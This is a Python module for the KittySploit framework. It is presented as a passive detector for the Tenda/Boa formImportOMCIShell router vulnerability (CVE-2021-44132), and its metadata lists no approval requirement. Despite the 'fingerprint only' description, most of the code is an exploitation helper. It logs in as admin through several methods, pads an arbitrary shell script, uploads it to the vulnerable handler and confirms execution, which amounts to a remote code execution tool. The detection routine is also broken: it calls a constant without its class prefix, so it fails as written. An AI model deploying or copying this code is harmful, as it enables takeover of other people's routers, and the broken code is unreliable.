#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Tenda Boa formImportOMCIShell upload/RCE surface (V12 V56.1.1.11 family)."""

from __future__ import annotations

from kittysploit import *
from lib.protocols.http.http_client import Http_client

import secrets
import time
from typing import Optional, Tuple
from urllib.parse import quote_plus, urlencode
class Module(Scanner, Http_client):
    __info__ = {
        "name": "Tenda formImportOMCIShell OMCI Import Detect",
        "description": (
            "Detects Tenda / Boa devices exposing formImportOMCIShell "
            "(CVE-2021-44132 class; Tenda V12 V56.1.1.11 candidate CVE). "
            "Fingerprint only — exploitation requires admin session."
        ),
        "author": ["KittySploit Team"],
        "severity": "high",
        "references": [
            "https://github.com/vuln-1/vuln/blob/main/Tenda/V12_V56.1.1.11/report-1.md",
            "https://nvd.nist.gov/vuln/detail/CVE-2021-44132",
        ],
        "tags": [
            "web",
            "scanner",
            "tenda",
            "boa",
            "boaform",
            "omci",
            "router",
            "upload",
            "rce-surface",
        ],
        "agent": {
            "risk": "passive",
            "effects": ["network_probe"],
            "expected_requests": 3,
            "reversible": True,
            "approval_required": False,
            "produces": ["tech_hints", "endpoints", "risk_signals"],
            "chain": {
                "suggested_followups": [
                    "exploits/linux/router/tenda_v12_form_import_omci_shell_rce",
                    "scanner/http/tenda_web_master_detect",
                ],
            },
        },
    }

    OMCI_SHELL_MIN_BYTES = 676
    HANDLER_OMCI_PATHS = (
        "/boaform/formImportOMCIShell",
        "/goform/formImportOMCIShell",
    )
    LOGIN_PATHS = (
        "/boaform/admin/formLogin",
        "/boaform/formLogin",
    )
    OMCI_SUCCESS_MARKER = "create file omcishell"

    omci_path = OptString(
        "/boaform/formImportOMCIShell",
        "formImportOMCIShell path (also try /goform/â€¦ on some builds)",
        required=False,
    )
    upload_mode = OptEnum(
        ["file", "form_string", "cdata"],
        "Multipart shape: Tenda V12 file field, --form-string, or C-DATA binary+load",
        required=False,
        default="file",
    )
    omci_field = OptString("file", "Multipart field name for the shell body (V12 uses file)", required=False)
    skip_login = OptBool(
        False,
        "Skip formLogin (lab auth-bypass image or existing session cookie on this client IP)",
        required=False,
        advanced=True,
    )
    login_style = OptEnum(
        ["auto", "tenda_hash", "boa_simple", "boa_psd"],
        "How to obtain a Boa admin session",
        required=False,
        default="auto",
    )
    timing_sleep = OptInteger(3, "Seconds embedded in shell for synchronous system() timing checks", required=False)

    @staticmethod
    def post_security_flag(input_val: str) -> str:
        """Tenda GPON postSecurityFlag checksum (HG9/HG10 family)."""
        i = 0
        csum = 0
        data = str(input_val)
        while i < len(data):
            if (i + 4) > len(data):
                if i < len(data):
                    csum += ord(data[i]) << 24
                if (i + 1) < len(data):
                    csum += ord(data[i + 1]) << 16
                if (i + 2) < len(data):
                    csum += ord(data[i + 2]) << 8
                break
            csum += (
                (ord(data[i]) << 24)
                + (ord(data[i + 1]) << 16)
                + (ord(data[i + 2]) << 8)
                + ord(data[i + 3])
            )
            i += 4
        csum = (csum & 0xFFFF) + (csum >> 16)
        csum &= 0xFFFF
        csum = (~csum) & 0xFFFF
        return data + "postSecurityFlag=" + str(csum)

    @classmethod
    def build_omci_shell_bytes(cls, shell_body: str, *, min_bytes: int = OMCI_SHELL_MIN_BYTES) -> bytes:
        body = str(shell_body or "").strip()
        if not body.startswith("#!"):
            body = "#!/bin/sh\n" + body
        if not body.endswith("\n"):
            body += "\n"
        raw = body.encode("utf-8")
        floor = max(int(min_bytes or Module.OMCI_SHELL_MIN_BYTES), 1)
        if len(raw) < floor:
            pad = floor - len(raw)
            raw += b"#" + (b"X" * (pad - 1))
        return raw

    @staticmethod
    def _login_failed(body: str) -> bool:
        low = (body or "").lower()
        if "bad password" in low or "password is incorrect" in low:
            return True
        if "login error" in low or "login failed" in low:
            return True
        return False

    def _opt_str(self, name: str, default: str = "") -> str:
        opt = getattr(self, name, default)
        if hasattr(opt, "value"):
            return str(opt.value if opt.value is not None else default)
        return str(opt if opt is not None else default)

    def _opt_bool(self, name: str) -> bool:
        opt = getattr(self, name, False)
        val = opt.value if hasattr(opt, "value") else opt
        if isinstance(val, str):
            return val.strip().lower() in ("true", "1", "yes", "on")
        return bool(val)

    def tenda_boa_login(self) -> Tuple[bool, str]:
        if self._opt_bool("skip_login"):
            return True, "skip_login enabled"

        if not hasattr(self, "http_request"):
            raise AttributeError("Tenda_boa mixin requires Http_client")

        user = self._opt_str("username", "admin")
        pwd = self._opt_str("password", "")
        style = self._opt_str("login_style", "auto").strip().lower() or "auto"

        def _try_hash() -> Tuple[bool, str]:
            payload = self.post_security_flag(
                f"username={user}&password={pwd}&save=Login&submit-url=%2Fadmin%2Flogin.asp&"
            )
            resp = self.http_request(
                method="POST",
                path="/boaform/admin/formLogin",
                data=payload,
                headers={"Content-Type": "application/x-www-form-urlencoded"},
                session=True,
            )
            text = resp.text if resp else ""
            if resp and int(resp.status_code or 0) < 400 and not self._login_failed(text):
                if "broadband device webserver" in text.lower() or "logout" in text.lower():
                    return True, "tenda_hash login (/boaform/admin/formLogin)"
                if not self._login_failed(text):
                    return True, "tenda_hash login accepted"
            return False, "tenda_hash login failed"

        def _try_simple(path: str, fields: dict) -> Tuple[bool, str]:
            body = urlencode(fields, quote_via=quote_plus)
            resp = self.http_request(
                method="POST",
                path=path,
                data=body,
                headers={"Content-Type": "application/x-www-form-urlencoded"},
                session=True,
            )
            text = resp.text if resp else ""
            if resp and int(resp.status_code or 0) < 400 and not self._login_failed(text):
                return True, f"login OK via {path}"
            return False, f"login failed via {path}"

        attempts = []
        if style in ("auto", "tenda_hash"):
            attempts.append(_try_hash)
        if style in ("auto", "boa_simple"):
            attempts.append(
                lambda: _try_simple(
                    "/boaform/formLogin",
                    {
                        "username": user,
                        "password": pwd,
                        "save": "Login",
                        "submit-url": "/login.asp",
                    },
                )
            )
        if style in ("auto", "boa_psd"):
            attempts.append(
                lambda: _try_simple(
                    "/boaform/admin/formLogin",
                    {"username": user, "psd": pwd, "password": pwd, "save": "Login"},
                )
            )

        for attempt in attempts:
            ok, detail = attempt()
            if ok:
                return True, detail
        return False, "all configured login methods failed"

    def _multipart_upload(
        self,
        script: bytes,
        *,
        path: str,
        timeout: float,
    ):
        mode = self._opt_str("upload_mode", "file").strip().lower() or "file"
        field = self._opt_str("omci_field", "file").strip() or "file"
        headers = {"Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8"}

        if mode == "form_string":
            text = script.decode("utf-8", errors="replace")
            return self.http_request(
                method="POST",
                path=path,
                files={field: (None, text)},
                headers=headers,
                session=True,
                timeout=timeout,
            )

        if mode == "cdata":
            files = [
                ("binary", ("omci.sh", script, "application/x-sh")),
                ("load", (None, "Import")),
            ]
            return self.http_request(
                method="POST",
                path=path,
                files=files,
                headers=headers,
                session=True,
                timeout=timeout,
            )

        filename = "omci.sh"
        return self.http_request(
            method="POST",
            path=path,
            files={field: (filename, script, "application/x-sh")},
            headers=headers,
            session=True,
            timeout=timeout,
        )

    def post_omci_shell(
        self,
        script: bytes,
        *,
        path: Optional[str] = None,
        timeout: Optional[float] = None,
    ) -> Tuple[bool, str, str]:
        if not hasattr(self, "http_request"):
            raise AttributeError("Tenda_boa mixin requires Http_client")

        sleep_floor = max(int(self._opt_str("timing_sleep", "3") or 3), 1)
        req_timeout = float(timeout if timeout is not None else sleep_floor + 30)

        target_path = (path or self._opt_str("omci_path") or Module.HANDLER_OMCI_PATHS[0]).strip()
        paths = [target_path] + [p for p in Module.HANDLER_OMCI_PATHS if p != target_path]

        last_body = ""
        for candidate in paths:
            started = time.time()
            resp = self._multipart_upload(script, path=candidate, timeout=req_timeout)
            elapsed = time.time() - started
            last_body = (resp.text or "") if resp else ""
            code = int(getattr(resp, "status_code", 0) or 0) if resp else 0
            if Module.OMCI_SUCCESS_MARKER in last_body:
                return True, f"{Module.OMCI_SUCCESS_MARKER} (HTTP {code}, {elapsed:.1f}s) via {candidate}", last_body
            if code == 200 and Module.OMCI_SUCCESS_MARKER.lower() in last_body.lower():
                return True, f"handler responded on {candidate}", last_body
        return False, f"OMCI import failed (last HTTP body: {last_body[:200]!r})", last_body

    def upload_and_run_shell_body(self, shell_body: str) -> Tuple[bool, str, float]:
        """Login (unless skipped), upload padded script, return (ok, detail, elapsed_seconds)."""
        ok_login, login_detail = self.tenda_boa_login()
        if not ok_login:
            return False, login_detail, 0.0

        script = self.build_omci_shell_bytes(shell_body)
        started = time.time()
        ok, detail, _ = self.post_omci_shell(script)
        elapsed = time.time() - started
        if ok_login and login_detail:
            detail = f"{login_detail}; {detail}"
        return ok, detail, elapsed

    port = OptPort(80, "HTTP port")
    ssl = OptBool(False, "Use HTTPS", required=False)

    def run(self):
        markers = (
            "formimportomcishell",
            "formimportomci",
            "/tmp/omcishell",
            "v56.1.1.11",
            "tenda",
        )
        found_path = ""

        for path in ("/", "/login.asp", "/admin/login.asp"):
            resp = self.http_request(method="GET", path=path, allow_redirects=True)
            if not resp:
                continue
            body = (resp.text or "").lower()
            if "formimportomcishell" in body:
                found_path = path
                break
            if any(m in body for m in markers[:3]) and "tenda" in body:
                found_path = path
                break

        for handler in HANDLER_OMCI_PATHS:
            probe = self.http_request(
                method="POST",
                path=handler,
                files={"file": (None, "")},
                headers={"Accept": "*/*"},
                session=False,
                timeout=15,
            )
            if not probe:
                continue
            text = (probe.text or "").lower()
            code = int(probe.status_code or 0)
            if code in (200, 302, 401, 403) and (
                "omcishell" in text
                or "login" in text
                or code == 200
            ):
                found_path = handler
                break

        if not found_path:
            return False

        self.set_info(
            severity="high",
            reason="Tenda/Boa formImportOMCIShell handler surface detected",
            endpoint=found_path,
            confidence="medium",
            related_cve="CVE-2021-44132",
        )
        return True
